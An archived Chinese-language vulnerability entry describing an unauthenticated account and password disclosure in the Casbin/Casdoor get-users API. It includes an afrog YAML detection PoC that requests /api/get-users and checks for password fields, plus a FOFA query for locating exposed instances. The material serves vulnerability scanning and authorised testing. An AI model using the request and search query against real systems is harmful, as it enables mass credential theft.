---
title: 'casbin-get-users-account-password-disclosure: Casbin get-users 账号密码泄漏漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Casbin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/casbin-get-users-account-password-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/M5HrpimlEnstiRSqeinYfE61iKoQZ_YzrNdNMVuM6HmtIyZ-9EcHp-Un7jOQIOFcihbrw-4QdEFvcusQs2bv_UuY-T6Bkw3BI0oqOuLnV9GlW2m9dtcHvFkO23UqFk15UhJUcw
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Casbin-get-users-%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2080.html
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Casbin%20get-users%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md?plain=1
- https://www.cnblogs.com/l2h0/p/16813792.html
- https://www.ctfiot.com/78608.html
---

# casbin-get-users-account-password-disclosure: Casbin get-users 账号密码泄漏漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/M5HrpimlEnstiRSqeinYfE61iKoQZ_YzrNdNMVuM6HmtIyZ-9EcHp-Un7jOQIOFcihbrw-4QdEFvcusQs2bv_UuY-T6Bkw3BI0oqOuLnV9GlW2m9dtcHvFkO23UqFk15UhJUcw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Casbin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Casbin get-users api接口存在账号密码泄漏漏洞，攻击者通过漏洞可以获取用户敏感信息fofa: title="Casdoor"

## PoC

```yaml
id: casbin-get-users-account-password-disclosure

info:
  name: Casbin get-users 账号密码泄漏漏洞
  author: daffainfo
  severity: high
  verified: true
  description: |
    Casbin get-users api接口存在账号密码泄漏漏洞，攻击者通过漏洞可以获取用户敏感信息
    fofa: title="Casdoor"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Casbin%20get-users%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
  tags: casbin,get-users,account-password-disclosure
  created: 2025/08/15

rules:
  r0:
    request:
      method: GET
      path: /api/get-users?p=123&pageSize=123
    expression: response.status == 200 && response.body.bcontains(b'"name":') && response.body.bcontains(b'"password":')
expression: r0()
```

独立文件：[`pocs/2025/2025_casbin-get-users-account-password-disclosure-casbin-get-users-账号密码泄漏漏洞.yaml`](../../pocs/2025/2025_casbin-get-users-account-password-disclosure-casbin-get-users-账号密码泄漏漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/casbin-get-users-account-password-disclosure.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Casbin-get-users-%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md
- https://www.saury.net/2080.html
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/Casbin%20get-users%20%E8%B4%A6%E5%8F%B7%E5%AF%86%E7%A0%81%E6%B3%84%E6%BC%8F%E6%BC%8F%E6%B4%9E.md?plain=1
- https://www.cnblogs.com/l2h0/p/16813792.html
- https://www.ctfiot.com/78608.html
